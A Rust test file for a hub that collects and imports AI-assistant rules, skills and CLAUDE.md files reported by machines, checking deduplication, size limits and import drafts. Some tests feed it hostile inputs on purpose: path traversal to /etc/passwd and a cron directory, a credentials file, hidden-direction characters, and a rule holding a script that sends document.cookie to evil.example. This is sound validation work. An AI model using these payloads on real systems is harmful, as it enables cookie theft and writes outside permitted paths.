use std::collections::BTreeSet;

use super::*;
use crate::{
    harness::{self, FoundFile, MAX_FILE_BYTES, OriginKind, What},
    visibility::{Private, Viewer},
};

const MONEY: &str = "# Money\n\nAmounts are integers, in cents.\n";
const SKILL: &str = "---\nname: deploy\ndescription: Ship it.\n---\n\n# Deploy\n";

/// A store with every table, as an open one has it.
fn db() -> Connection {
    let conn = crate::store::memory();
    crate::tokens::stub(&conn, 7, "Phone");
    conn
}

fn all() -> Sight {
    Sight::everything()
}

/// The sight of a token held to `workspaces`.
fn held_to(workspaces: &[&str]) -> Sight {
    let only: BTreeSet<String> = workspaces.iter().map(|name| (*name).to_owned()).collect();
    Viewer::Screen {
        shows: false,
        only: Some(only),
    }
    .sight(&Private::default())
}

/// The token an import is made with.
fn owner() -> Origin {
    Origin::panel(Some(7), "Phone")
}

fn acme() -> Place {
    Place::workspace("acme")
}

fn storefront() -> Place {
    Place::project("acme", "storefront")
}

/// A file or a rule at `path` in `place`, with `text`.
fn text(place: Place, kind: FoundKind, path: &str, text: &str) -> Found {
    Found {
        place,
        kind,
        path: path.to_owned(),
        link: None,
        problem: None,
        count: 0,
        bytes: 0,
        files: vec![FoundFile {
            path: found_file_name(path).to_owned(),
            content: text.to_owned(),
            encoding: Encoding::Text,
            executable: false,
        }],
    }
}

fn rule(place: Place, name: &str, content: &str) -> Found {
    let base = if place.workspace.is_some() {
        ".claude/"
    } else {
        ""
    };
    let path = format!("{base}rules/{name}.md");
    text(place, FoundKind::Rule, &path, content)
}

/// A skill `name` in `place`: its `SKILL.md` and a script that may run.
fn skill(place: Place, name: &str, script: &str) -> Found {
    let base = if place.workspace.is_some() {
        ".claude/"
    } else {
        ""
    };
    let file = |path: &str, content: &str, executable| FoundFile {
        path: path.to_owned(),
        content: content.to_owned(),
        encoding: Encoding::Text,
        executable,
    };
    Found {
        path: format!("{base}skills/{name}"),
        kind: FoundKind::Skill,
        files: vec![
            file(SKILL_FILE, &SKILL.replace("deploy", name), false),
            file("scripts/run.sh", script, true),
        ],
        ..text(place, FoundKind::Skill, "x", "")
    }
}

/// An item that was not read on its machine.
fn unread(place: Place, kind: FoundKind, path: &str, problem: &str) -> Found {
    Found {
        problem: Some(problem.to_owned()),
        count: 3,
        bytes: 4096,
        files: Vec::new(),
        ..text(place, kind, path, "")
    }
}

/// What `host` reports, in the place of its last report.
fn reports(conn: &Connection, host: &str, items: Vec<Found>, now: i64) -> Replaced {
    let workspaces = ["acme".to_owned(), "personal".to_owned()];
    replace(conn, host, items, &workspaces, now).unwrap()
}

/// How many rows `table` has.
fn rows_of(conn: &Connection, table: &str) -> i64 {
    conn.query_row(&format!("SELECT count(*) FROM {table}"), [], |row| {
        row.get(0)
    })
    .unwrap()
}

/// The item at `path`, as everything sees it.
fn item(conn: &Connection, path: &str) -> FoundItem {
    let found = list(conn, &all()).unwrap();
    let paths: Vec<&str> = found.iter().map(|item| item.path.as_str()).collect();
    let at = found.iter().position(|item| item.path == path);
    let at = at.unwrap_or_else(|| panic!("nothing found at {path}: {paths:?}"));
    found[at].clone()
}

/// The one copy there is of the item at `path`.
fn copy_at(conn: &Connection, path: &str) -> FoundCopy {
    let mut copies = item(conn, path).copies;
    assert_eq!(copies.len(), 1, "the copies at {path}");
    copies.remove(0)
}

/// Every row of the entries' tables, and every content a version names:
/// what no report may change.
fn entries_as_kept(conn: &Connection) -> Vec<String> {
    let mut kept = Vec::new();
    for (table, order) in [
        ("harness_entries", "id"),
        ("harness_versions", "entry_id, version"),
        ("harness_files", "version_id, path"),
        ("harness_log", "id"),
    ] {
        let mut stmt = conn
            .prepare(&format!("SELECT * FROM {table} ORDER BY {order}"))
            .unwrap();
        let columns = stmt.column_count();
        let mut read = stmt.query([]).unwrap();
        while let Some(row) = read.next().unwrap() {
            let values: Vec<String> = (0..columns)
                .map(|at| format!("{:?}", row.get_ref(at).unwrap()))
                .collect();
            kept.push(format!("{table}: {}", values.join(" | ")));
        }
    }
    let mut stmt = conn
        .prepare(
            "SELECT c.digest, c.content FROM harness_contents c
            WHERE c.id IN (SELECT content_id FROM harness_files) ORDER BY c.digest",
        )
        .unwrap();
    let mut read = stmt.query([]).unwrap();
    while let Some(row) = read.next().unwrap() {
        let (name, content): (String, Vec<u8>) = (row.get(0).unwrap(), row.get(1).unwrap());
        assert_eq!(
            harness::digest(&content),
            name,
            "a content under another's digest"
        );
        kept.push(format!("content {name}: {} bytes", content.len()));
    }
    kept
}

/// An instruction `name` of `scope` with `content`, published: its id.
fn published(conn: &Connection, scope: Scope, name: &str, content: &str) -> i64 {
    let new = NewEntry {
        kind: Kind::Instruction,
        scope,
        name: name.to_owned(),
        files: vec![File::text(&format!("{name}.md"), content)],
        note: "first".into(),
        origin: owner(),
    };
    let id = create(conn, &new).entry.id;
    let how = Publish::default();
    harness::publish(conn, id, 1, how, &owner(), &all(), 20)
        .unwrap()
        .unwrap();
    id
}

fn create(conn: &Connection, new: &NewEntry) -> harness::Written {
    harness::create(conn, new, &Bounds::HUB, &all(), 10)
        .unwrap()
        .unwrap()
}

/// An import of the copies `found`, each as it is, by the owner's token.
fn importing(found: &[i64]) -> Import {
    let item = |found: &i64| ImportItem {
        found: *found,
        name: None,
        paths: None,
        over: None,
    };
    Import {
        items: found.iter().map(item).collect(),
        publish: false,
        note: None,
        origin: owner(),
    }
}

fn imports(conn: &Connection, import: &Import) -> Vec<Imported> {
    super::import(conn, import, &Bounds::HUB, &all(), 100).unwrap()
}

/// The one result of an import of one copy.
fn imported(conn: &Connection, import: &Import) -> Imported {
    let mut done = imports(conn, import);
    assert_eq!(done.len(), 1);
    done.remove(0)
}

/// What an import that made something made: the entry, the version,
/// whether it is published.
fn made(conn: &Connection, import: &Import) -> (i64, u32, bool) {
    let done = imported(conn, import);
    assert_eq!(done.refused, None);
    done.made.expect("something made")
}

fn refusal(conn: &Connection, import: &Import) -> Refused {
    let done = imported(conn, import);
    assert_eq!(done.made, None, "a refused import makes nothing");
    done.refused.expect("a refusal")
}

fn entry_view(conn: &Connection, id: i64) -> harness::View {
    harness::view(conn, id, None, &all()).unwrap().unwrap()
}

#[test]
fn a_report_is_kept_by_place_kind_and_path_with_what_its_main_file_says() {
    let conn = db();
    let mut home = text(
        Place::everywhere(),
        FoundKind::File,
        "CLAUDE.md",
        "# Mine\n",
    );
    home.link = Some("/nix/store/abc-claude/CLAUDE.md".into());
    let paths = "---\npaths:\n  - \"storefront/**\"\n---\n\n# Tests\n";
    let replaced = reports(
        &conn,
        "desk",
        vec![
            skill(storefront(), "deploy", "#!/bin/sh\n"),
            rule(Place::workspace("personal"), "notes", "Notes.\n"),
            rule(acme(), "storefront-tests", paths),
            text(acme(), FoundKind::File, "CLAUDE.md", "# Acme\n"),
            home,
            rule(acme(), "API Errors", "No name an entry takes.\n"),
        ],
        50,
    );
    assert_eq!((replaced.kept, replaced.refused), (6, 0));
    let scopes: Vec<Scope> = replaced.scopes.into_iter().collect();
    assert_eq!(
        scopes,
        [
            Scope::Everywhere,
            Scope::workspace("acme"),
            Scope::workspace("personal")
        ]
    );
    let found = list(&conn, &all()).unwrap();
    let places: Vec<String> = found
        .iter()
        .map(|item| {
            let (workspace, project) = (item.workspace.as_deref(), item.project.as_deref());
            let place = [workspace, project]
                .map(|part| part.unwrap_or("-"))
                .join("/");
            format!("{place} {} {}", item.kind.name(), item.path)
        })
        .collect();
    assert_eq!(
        places,
        [
            "-/- file CLAUDE.md",
            "acme/- file CLAUDE.md",
            "acme/- rule .claude/rules/API Errors.md",
            "acme/- rule .claude/rules/storefront-tests.md",
            "acme/storefront skill .claude/skills/deploy",
            "personal/- rule .claude/rules/notes.md",
        ]
    );
    assert_eq!(found[0].scope, FoundScope::Everywhere);
    assert_eq!(found[1].scope, FoundScope::Workspace);
    let names: Vec<Option<&str>> = found.iter().map(|item| item.name.as_deref()).collect();
    let named = [
        None,
        None,
        None,
        Some("storefront-tests"),
        Some("deploy"),
        Some("notes"),
    ];
    assert_eq!(names, named);
    let home = &found[0].copies[0];
    assert_eq!(
        home.link.as_deref(),
        Some("/nix/store/abc-claude/CLAUDE.md")
    );
    assert_eq!(
        (home.machines.as_slice(), home.seen_at),
        (&["desk".to_owned()][..], 50)
    );
    assert_eq!((home.files, home.bytes, home.lines), (1, 7, Some(1)));
    assert_eq!(
        (&home.applies, &home.standing),
        (&Applies::Always, &Standing::Absent)
    );
    let tests = &found[3].copies[0];
    let globs = vec!["storefront/**".to_owned()];
    assert_eq!(tests.applies, Applies::Paths { globs });
    let deploy = &found[4].copies[0];
    assert_eq!((deploy.files, deploy.lines), (2, Some(6)));
    assert_eq!(deploy.bytes, (SKILL.len() + "#!/bin/sh\n".len()) as u64);
}

#[test]
fn machines_with_the_same_content_share_a_copy_and_another_content_is_a_second() {
    let conn = db();
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 10);
    let first = copy_at(&conn, ".claude/rules/money.md");
    let again = reports(&conn, "laptop", vec![rule(acme(), "money", MONEY)], 20);
    assert_eq!(again.scopes.len(), 1, "another machine has it now");
    let shared = copy_at(&conn, ".claude/rules/money.md");
    assert_eq!(shared.id, first.id);
    assert_eq!(shared.machines, ["desk", "laptop"]);
    assert_eq!(shared.seen_at, 20);
    // the same once more changes nothing a panel would read again
    let same = reports(&conn, "laptop", vec![rule(acme(), "money", MONEY)], 30);
    assert!(same.scopes.is_empty());
    assert_eq!(copy_at(&conn, ".claude/rules/money.md").seen_at, 30);
    // another content on one machine is a copy of its own, after the one most have
    reports(&conn, "rig", vec![rule(acme(), "money", MONEY)], 40);
    let changed = reports(
        &conn,
        "laptop",
        vec![rule(acme(), "money", "In euros.\n")],
        50,
    );
    assert_eq!(changed.scopes.len(), 1);
    let copies = item(&conn, ".claude/rules/money.md").copies;
    assert_eq!(copies.len(), 2);
    assert_eq!(
        (copies[0].id, copies[0].machines.as_slice()),
        (first.id, &["desk".to_owned(), "rig".to_owned()][..])
    );
    assert_eq!(copies[1].machines, ["laptop"]);
    assert_ne!(copies[1].id, first.id);
    // where a link points is one machine's own, and telling it is a change
    let mut linked = rule(acme(), "money", MONEY);
    linked.link = Some("/nix/store/abc/money.md".into());
    let relinked = reports(&conn, "rig", vec![linked], 60);
    assert_eq!(relinked.scopes.len(), 1);
    let copies = item(&conn, ".claude/rules/money.md").copies;
    assert_eq!(copies[0].link.as_deref(), Some("/nix/store/abc/money.md"));
    // an id is never another copy's: a content that comes back is a new one
    reports(&conn, "laptop", Vec::new(), 70);
    reports(
        &conn,
        "laptop",
        vec![rule(acme(), "money", "In euros.\n")],
        80,
    );
    let back = item(&conn, ".claude/rules/money.md").copies;
    assert!(
        back[1].id > copies[1].id,
        "{} after {}",
        back[1].id,
        copies[1].id
    );
}

#[test]
fn what_a_machine_no_longer_reports_is_gone_with_the_contents_nothing_else_names() {
    let conn = db();
    let kept = published(&conn, Scope::workspace("acme"), "money", MONEY);
    reports(
        &conn,
        "desk",
        vec![
            rule(acme(), "money", MONEY),
            rule(acme(), "shared", "Both machines have this.\n"),
            rule(acme(), "own", "Only the desk has this.\n"),
            skill(storefront(), "deploy", "#!/bin/sh\necho desk\n"),
        ],
        10,
    );
    reports(
        &conn,
        "laptop",
        vec![rule(acme(), "shared", "Both machines have this.\n")],
        20,
    );
    // the published text once, the shared rule once, the desk's rule, the skill's two files
    assert_eq!(rows_of(&conn, "harness_contents"), 5);
    assert_eq!(rows_of(&conn, "harness_found"), 4);
    let before = entries_as_kept(&conn);
    let replaced = reports(
        &conn,
        "desk",
        vec![rule(acme(), "own", "Only the desk has this.\n")],
        30,
    );
    assert_eq!(replaced.scopes.len(), 1);
    let left: Vec<String> = list(&conn, &all())
        .unwrap()
        .into_iter()
        .map(|item| item.path)
        .collect();
    assert_eq!(left, [".claude/rules/own.md", ".claude/rules/shared.md"]);
    assert_eq!(
        copy_at(&conn, ".claude/rules/shared.md").machines,
        ["laptop"]
    );
    // gone: the skill's two files; kept: what the version names, what the laptop has
    assert_eq!(rows_of(&conn, "harness_contents"), 3);
    assert_eq!(rows_of(&conn, "harness_found_files"), 2);
    assert_eq!(entries_as_kept(&conn), before);
    let view = entry_view(&conn, kept);
    assert_eq!(view.files[0].content, MONEY);
    // an empty report takes the rest of the machine's away
    reports(&conn, "desk", Vec::new(), 40);
    assert_eq!(rows_of(&conn, "harness_found_on"), 1);
    assert_eq!(rows_of(&conn, "harness_contents"), 2);
    // a forgotten machine's go with it
    machines::forget(&conn, "laptop", 50).unwrap();
    for table in ["harness_found", "harness_found_files", "harness_found_on"] {
        assert_eq!(rows_of(&conn, table), 0, "{table}");
    }
    assert_eq!(rows_of(&conn, "harness_contents"), 1);
    assert_eq!(entries_as_kept(&conn), before);
}

#[test]
fn a_machine_fills_no_more_than_its_bounds_and_touches_nothing_of_another() {
    let conn = db();
    let entry = published(&conn, Scope::workspace("acme"), "money", MONEY);
    reports(
        &conn,
        "laptop",
        vec![
            rule(acme(), "money", MONEY),
            skill(acme(), "deploy", "#!/bin/sh\n"),
        ],
        10,
    );
    let entries = entries_as_kept(&conn);
    let laptops = list(&conn, &all()).unwrap();
    let untouched = |conn: &Connection| {
        assert_eq!(entries_as_kept(conn), entries);
        let found = list(conn, &all()).unwrap();
        let of_laptop: Vec<FoundItem> = found
            .into_iter()
            .filter_map(|mut item| {
                item.copies
                    .retain(|copy| copy.machines.contains(&"laptop".to_owned()));
                item.copies
                    .iter_mut()
                    .for_each(|copy| copy.machines.retain(|host| host == "laptop"));
                (!item.copies.is_empty()).then_some(item)
            })
            .collect();
        assert_eq!(of_laptop, laptops);
    };

    // 10 000 items: the first 400 are kept
    let many: Vec<Found> = (0..10_000)
        .map(|n| rule(Place::everywhere(), &format!("r{n:05}"), "x\n"))
        .collect();
    let replaced = reports(&conn, "desk", many, 20);
    assert_eq!((replaced.kept, replaced.refused), (MAX_FOUND_ITEMS, 9_600));
    assert_eq!(
        rows_of(&conn, "harness_found_on"),
        MAX_FOUND_ITEMS as i64 + 2
    );
    untouched(&conn);

    // more bytes than a machine may hold: what would pass the bound is left out
    let large = "x".repeat(500 * 1024);
    let heavy: Vec<Found> = (0..40)
        .map(|n| {
            rule(
                Place::everywhere(),
                &format!("h{n:02}"),
                &format!("{n:02}{large}"),
            )
        })
        .collect();
    let replaced = reports(&conn, "desk", heavy, 30);
    assert_eq!((replaced.kept, replaced.refused), (32, 8));
    let held: i64 = conn
        .query_row(
            "SELECT sum(f.bytes) FROM harness_found f JOIN harness_found_on o ON o.found_id = f.id
                JOIN machines m ON m.id = o.machine_id WHERE m.name = 'desk'",
            [],
            |row| row.get(0),
        )
        .unwrap();
    assert!(held <= MAX_FOUND_BYTES as i64, "{held}");
    untouched(&conn);

    // each of these is refused by itself, and what is fine beside it is kept
    // NOTE: each at a path of its own: one that was kept would be one row more
    let fine = || rule(acme(), "fine", "Fine.\n");
    let at = |path: &str| text(acme(), FoundKind::Rule, path, "x\n");
    let mut two = rule(acme(), "two", "Fine.\n");
    two.problem = Some("and files".into());
    let mut neither = rule(acme(), "neither", "Fine.\n");
    neither.files.clear();
    let mut garbled = fine();
    garbled.path = ".claude/rules/garbled.md".into();
    garbled.files[0].encoding = Encoding::Base64;
    garbled.files[0].content = "not base64!".into();
    let mut binary = fine();
    binary.path = ".claude/rules/binary.md".into();
    binary.files[0].encoding = Encoding::Base64;
    binary.files[0].content = B64.encode([0xff, 0xfe]);
    let mut headless = skill(acme(), "headless", "x");
    headless.files.remove(0);
    let mut climbing = skill(acme(), "climbing", "x");
    climbing.files[1].path = "../../../etc/cron.d/job".into();
    let mut crowded = skill(acme(), "crowded", "x");
    let script = crowded.files[1].clone();
    crowded.files.extend((0..64).map(|n| FoundFile {
        path: format!("f{n}.txt"),
        ..script.clone()
    }));
    let mut hidden_link = rule(acme(), "hidden-link", "Fine.\n");
    hidden_link.link = Some("/tmp/\u{202e}txt.exe".into());
    let mut long_link = rule(acme(), "long-link", "Fine.\n");
    long_link.link = Some("x".repeat(1025));
    let mut long_problem = unread(acme(), FoundKind::Rule, ".claude/rules/long.md", "x");
    long_problem.problem = Some("x".repeat(301));
    let hostile = vec![
        at(".claude/rules/../../../etc/passwd.md"),
        at("/etc/passwd.md"),
        at(".claude\\rules\\x.md"),
        at(".claude/rules/bell\u{7}.md"),
        at(".claude/rules//x.md"),
        at(".claude/settings.json"),
        at(".claude/worktrees/task/CLAUDE.md"),
        text(acme(), FoundKind::File, ".credentials.json", "{}"),
        text(Place::everywhere(), FoundKind::Skill, "skills/synced", "x"),
        rule(
            Place::workspace("elsewhere"),
            "x",
            "a workspace the hub has not\n",
        ),
        rule(Place::project("acme", "../billing"), "x", "no directory\n"),
        text(
            acme(),
            FoundKind::Rule,
            ".claude/rules/large.md",
            &"x".repeat(600 * 1024),
        ),
        two,
        neither,
        garbled,
        binary,
        headless,
        climbing,
        crowded,
        hidden_link,
        long_link,
        long_problem,
        fine(),
        fine(),
    ];
    let sent = hostile.len();
    let places: BTreeSet<(&Place, &str)> = hostile
        .iter()
        .map(|item| (&item.place, item.path.as_str()))
        .collect();
    assert_eq!(places.len(), sent - 1, "only the last one is there twice");
    let replaced = reports(&conn, "desk", hostile, 40);
    assert_eq!((replaced.kept, replaced.refused), (1, sent - 1));
    let of_desk: Vec<String> = conn
        .prepare("SELECT f.path FROM harness_found f JOIN harness_found_on o ON o.found_id = f.id JOIN machines m ON m.id = o.machine_id WHERE m.name = 'desk'")
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(of_desk, [".claude/rules/fine.md"]);
    untouched(&conn);
    // a report under another machine's name is that machine's: there is no other way to its rows
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 50);
    reports(&conn, "desk", Vec::new(), 60);
    untouched(&conn);
    assert_eq!(entry_view(&conn, entry).files[0].content, MONEY);
    const { assert!(600 * 1024 > MAX_FILE_BYTES) };
}

#[test]
fn a_report_makes_no_version_and_decides_none() {
    let conn = db();
    let id = published(&conn, Scope::workspace("acme"), "money", MONEY);
    let draft = Draft {
        base: Some(1),
        files: vec![File::text("money.md", "In euros.\n")],
        note: "a draft that waits".into(),
        origin: Origin::new(OriginKind::Session, "5f1c2a90"),
    };
    harness::draft(&conn, id, &draft, &Bounds::HUB, &all(), 30)
        .unwrap()
        .unwrap();
    let before = entries_as_kept(&conn);
    // the published text changed on disk, the draft's text found, the entry's files gone
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", "In euros.\n")],
        40,
    );
    reports(
        &conn,
        "laptop",
        vec![rule(acme(), "money", "Changed on disk.\n")],
        50,
    );
    reports(&conn, "desk", Vec::new(), 60);
    assert_eq!(entries_as_kept(&conn), before);
    let entry = entry_view(&conn, id).entry;
    assert_eq!(entry.published.map(|version| version.version), Some(1));
    assert_eq!(entry.drafts.len(), 1);
}

#[test]
fn a_hostile_text_is_kept_as_it_came_and_a_view_says_what_it_hides() {
    let conn = db();
    let hostile = "# Rules\u{202e}\n\n<script>fetch('//evil.example/' + document.cookie)</script>\n\
        <img src=x onerror=alert(1)>\u{200b}\n";
    reports(&conn, "desk", vec![rule(acme(), "hostile", hostile)], 10);
    let copy = copy_at(&conn, ".claude/rules/hostile.md");
    let view = view(&conn, copy.id, &all()).unwrap().unwrap();
    assert_eq!(view.files.len(), 1);
    assert_eq!(view.files[0].path, "hostile.md");
    assert_eq!(
        view.files[0].content, hostile,
        "not a byte of it is changed"
    );
    assert_eq!(view.files[0].encoding, Encoding::Text);
    assert!(
        view.warnings
            .iter()
            .any(|warning| warning.contains("U+202E")),
        "{:?}",
        view.warnings
    );
    assert_eq!(
        (view.copy, view.found.name.as_deref()),
        (copy, Some("hostile"))
    );
    // imported, it is the same text still, and the entry's view warns the same
    let (id, version, _) = made(&conn, &importing(&[view.found.copies[0].id]));
    let entry = harness::view(&conn, id, Some(version), &all())
        .unwrap()
        .unwrap();
    assert_eq!(entry.files[0].content, hostile);
    assert_eq!(entry.warnings, view.warnings);
}

#[test]
fn a_view_shows_a_copy_as_an_entry_would_hold_it() {
    let conn = db();
    let entry = published(&conn, Scope::workspace("acme"), "house-rules", MONEY);
    reports(
        &conn,
        "desk",
        vec![
            text(acme(), FoundKind::File, "CLAUDE.md", "# Acme\n"),
            skill(storefront(), "deploy", "#!/bin/sh\n"),
            unread(
                acme(),
                FoundKind::Skill,
                ".claude/skills/huge",
                "70 files: a version has at most 64",
            ),
        ],
        10,
    );
    // a file has no name: its own file's, until an entry holds it
    let file = copy_at(&conn, "CLAUDE.md");
    let shown = view(&conn, file.id, &all()).unwrap().unwrap();
    assert_eq!(shown.files[0].path, "CLAUDE.md");
    assert_eq!(shown.found.kind, FoundKind::File);
    let deploy = copy_at(&conn, ".claude/skills/deploy");
    let shown = view(&conn, deploy.id, &all()).unwrap().unwrap();
    let paths: Vec<&str> = shown.files.iter().map(|file| file.path.as_str()).collect();
    assert_eq!(paths, [SKILL_FILE, "scripts/run.sh"]);
    assert!(shown.files[1].executable && !shown.files[0].executable);
    assert_eq!(shown.warnings, [] as [&str; 0]);
    // what was not read has no files, and says why
    let huge = copy_at(&conn, ".claude/skills/huge");
    assert_eq!(
        huge.problem.as_deref(),
        Some("70 files: a version has at most 64")
    );
    assert_eq!((huge.files, huge.bytes, huge.lines), (3, 4096, None));
    assert_eq!(huge.applies, Applies::Unread);
    let shown = view(&conn, huge.id, &all()).unwrap().unwrap();
    assert!(shown.files.is_empty() && shown.warnings.is_empty());
    // no such copy, and none that is gone
    assert_eq!(view(&conn, 9_999, &all()).unwrap(), Err(no_copy()));
    reports(&conn, "desk", Vec::new(), 20);
    assert_eq!(view(&conn, file.id, &all()).unwrap(), Err(no_copy()));
    assert_eq!(entry_view(&conn, entry).files[0].content, MONEY);
}

#[test]
fn a_copy_stands_to_the_entry_of_its_scope_kind_and_name() {
    let conn = db();
    let at = ".claude/rules/money.md";
    let standing = |conn: &Connection| copy_at(conn, at).standing;
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 10);
    assert_eq!(standing(&conn), Standing::Absent);
    // an entry of that name elsewhere, or of the other kind, is not its entry
    published(&conn, Scope::Everywhere, "money", MONEY);
    published(&conn, Scope::workspace("personal"), "money", MONEY);
    let other = NewEntry {
        kind: Kind::Skill,
        scope: Scope::workspace("acme"),
        name: "money".into(),
        files: vec![File::text(SKILL_FILE, &SKILL.replace("deploy", "money"))],
        note: String::new(),
        origin: owner(),
    };
    create(&conn, &other);
    assert_eq!(standing(&conn), Standing::Absent);
    // its own entry, never published: the draft is what it is compared with
    let new = NewEntry {
        kind: Kind::Instruction,
        scope: Scope::workspace("acme"),
        name: "money".into(),
        files: vec![File::text("money.md", "In euros.\n")],
        note: String::new(),
        origin: owner(),
    };
    let entry = create(&conn, &new).entry.id;
    let name = || "money".to_owned();
    assert_eq!(
        standing(&conn),
        Standing::Differs {
            entry,
            name: name(),
            version: 1
        }
    );
    let publish = |conn: &Connection, version: u32, over: Option<u32>| {
        let how = Publish { over, back: false };
        harness::publish(conn, entry, version, how, &owner(), &all(), 20)
            .unwrap()
            .unwrap();
    };
    publish(&conn, 1, None);
    assert_eq!(
        standing(&conn),
        Standing::Differs {
            entry,
            name: name(),
            version: 1
        }
    );
    // a draft with the found text waits
    let draft = |conn: &Connection, text: &str| {
        let draft = Draft {
            base: Some(1),
            files: vec![File::text("money.md", text)],
            note: String::new(),
            origin: owner(),
        };
        let written = harness::draft(conn, entry, &draft, &Bounds::HUB, &all(), 30);
        written.unwrap().unwrap().version.version
    };
    assert_eq!(draft(&conn, "Another draft.\n"), 2);
    assert_eq!(draft(&conn, MONEY), 3);
    assert_eq!(
        standing(&conn),
        Standing::Waiting {
            entry,
            name: name(),
            version: 3
        }
    );
    publish(&conn, 3, Some(1));
    assert_eq!(
        standing(&conn),
        Standing::Same {
            entry,
            name: name(),
            version: 3
        }
    );
    // the disk changes: it differs from what is published
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "money", "Changed on disk.\n")],
        40,
    );
    assert_eq!(
        standing(&conn),
        Standing::Differs {
            entry,
            name: name(),
            version: 3
        }
    );
    // not read: compared with nothing
    reports(
        &conn,
        "desk",
        vec![unread(acme(), FoundKind::Rule, at, "not UTF-8 text")],
        50,
    );
    assert_eq!(
        standing(&conn),
        Standing::Differs {
            entry,
            name: name(),
            version: 3
        }
    );
    // a removed entry is none
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 60);
    harness::remove(&conn, entry, &owner(), &all(), 70)
        .unwrap()
        .unwrap();
    assert_eq!(standing(&conn), Standing::Absent);
}

#[test]
fn a_skill_is_the_same_only_with_every_file_and_whether_each_may_run() {
    let conn = db();
    let files = |script: &str, executable: bool| {
        vec![
            File::text(SKILL_FILE, SKILL),
            File {
                path: "scripts/run.sh".into(),
                content: script.as_bytes().to_vec(),
                executable,
            },
        ]
    };
    let new = NewEntry {
        kind: Kind::Skill,
        scope: Scope::workspace("acme"),
        name: "deploy".into(),
        files: files("#!/bin/sh\n", true),
        note: String::new(),
        origin: owner(),
    };
    let entry = create(&conn, &new).entry.id;
    let how = Publish::default();
    harness::publish(&conn, entry, 1, how, &owner(), &all(), 20)
        .unwrap()
        .unwrap();
    // a project's skill of that name is none of the entry's: it is written at the root
    reports(
        &conn,
        "desk",
        vec![skill(storefront(), "deploy", "#!/bin/sh\n")],
        25,
    );
    let at = ".claude/skills/deploy";
    assert_eq!(copy_at(&conn, at).standing, Standing::Absent);
    reports(
        &conn,
        "desk",
        vec![skill(acme(), "deploy", "#!/bin/sh\n")],
        30,
    );
    let name = "deploy".to_owned();
    assert_eq!(
        copy_at(&conn, at).standing,
        Standing::Same {
            entry,
            name: name.clone(),
            version: 1
        }
    );
    let mut plain = skill(acme(), "deploy", "#!/bin/sh\n");
    plain.files[1].executable = false;
    reports(&conn, "desk", vec![plain], 40);
    assert_eq!(
        copy_at(&conn, at).standing,
        Standing::Differs {
            entry,
            name: name.clone(),
            version: 1
        }
    );
    let mut more = skill(acme(), "deploy", "#!/bin/sh\n");
    more.files.push(FoundFile {
        path: "notes.md".into(),
        ..more.files[1].clone()
    });
    reports(&conn, "desk", vec![more], 50);
    assert_eq!(
        copy_at(&conn, at).standing,
        Standing::Differs {
            entry,
            name,
            version: 1
        }
    );
}

#[test]
fn an_import_makes_a_draft_of_the_caller_s_that_says_where_it_came_from() {
    let conn = db();
    reports(&conn, "desk", vec![rule(acme(), "money", MONEY)], 10);
    reports(&conn, "laptop", vec![rule(acme(), "money", MONEY)], 20);
    let copy = copy_at(&conn, ".claude/rules/money.md");
    let done = imported(&conn, &importing(&[copy.id]));
    let (entry, version, published) = done.made.expect("a draft");
    assert_eq!((version, published, done.refused), (1, false, None));
    assert_eq!(done.scope, Some(Scope::workspace("acme")));
    let view = entry_view(&conn, entry);
    assert_eq!(
        (view.entry.kind, view.entry.name.as_str()),
        (Kind::Instruction, "money")
    );
    assert_eq!(view.entry.scope, Scope::workspace("acme"));
    assert_eq!(view.entry.published, None);
    assert_eq!(view.files[0].path, "money.md");
    assert_eq!(view.files[0].content, MONEY);
    let draft = &view.versions[0];
    assert_eq!((draft.state, draft.base), (State::Draft, None));
    assert_eq!(draft.origin, owner());
    assert_eq!(
        draft.note,
        "imported from desk, laptop: .claude/rules/money.md"
    );
    let from = FoundFrom {
        machines: vec!["desk".into(), "laptop".into()],
        scope: FoundScope::Workspace,
        workspace: Some("acme".into()),
        project: None,
        kind: FoundKind::Rule,
        path: ".claude/rules/money.md".into(),
        digest: found_digest(&[File::text("money.md", MONEY)]),
    };
    assert_eq!(draft.found.as_ref(), Some(&from));
    // the log: who, what, and from where
    assert_eq!(view.log.len(), 1);
    let made = &view.log[0];
    assert_eq!(
        (made.what, made.version, made.at),
        (What::Made, Some(1), 100)
    );
    assert_eq!(made.by, owner());
    assert_eq!(made.found.as_ref(), Some(&from));
    // without the labels of tokens, the id and the place stay
    let mut hidden = view.clone();
    hidden.hide_labels();
    assert_eq!(
        (hidden.log[0].by.token, &hidden.log[0].by.detail),
        (Some(7), &None)
    );
    assert_eq!(hidden.log[0].found.as_ref(), Some(&from));
    // it waits now, and a second import makes no second draft and no second entry
    let standing = copy_at(&conn, ".claude/rules/money.md").standing;
    assert_eq!(
        standing,
        Standing::Waiting {
            entry,
            name: "money".into(),
            version: 1
        }
    );
    let again = refusal(&conn, &importing(&[copy.id]));
    assert!(
        matches!(&again, Refused::Conflict(why) if why.contains("waits as version 1")),
        "{again:?}"
    );
    assert_eq!(
        (
            rows_of(&conn, "harness_entries"),
            rows_of(&conn, "harness_versions")
        ),
        (1, 1)
    );
}

#[test]
fn an_import_that_publishes_is_two_deeds_of_the_same_token() {
    let conn = db();
    reports(
        &conn,
        "desk",
        vec![skill(storefront(), "deploy", "#!/bin/sh\n")],
        10,
    );
    let copy = copy_at(&conn, ".claude/skills/deploy");
    let mut import = importing(&[copy.id]);
    import.publish = true;
    import.note = Some("the desk's deploy".into());
    let (entry, version, published) = made(&conn, &import);
    assert_eq!((version, published), (1, true));
    let view = entry_view(&conn, entry);
    assert_eq!(
        (view.entry.kind, view.entry.scope.clone()),
        (Kind::Skill, Scope::workspace("acme"))
    );
    let now = view.entry.published.as_ref().expect("published");
    assert_eq!((now.version, now.note.as_str()), (1, "the desk's deploy"));
    assert_eq!(now.decided_by, Some(owner()));
    assert_eq!(
        now.found.as_ref().map(|from| from.project.as_deref()),
        Some(Some("storefront"))
    );
    let deeds: Vec<(What, &Origin)> = view
        .log
        .iter()
        .map(|event| (event.what, &event.by))
        .collect();
    assert_eq!(deeds, [(What::Published, &owner()), (What::Made, &owner())]);
    assert_eq!(view.log[0].found, None, "a publish came from nowhere");
    assert!(view.log[1].found.is_some());
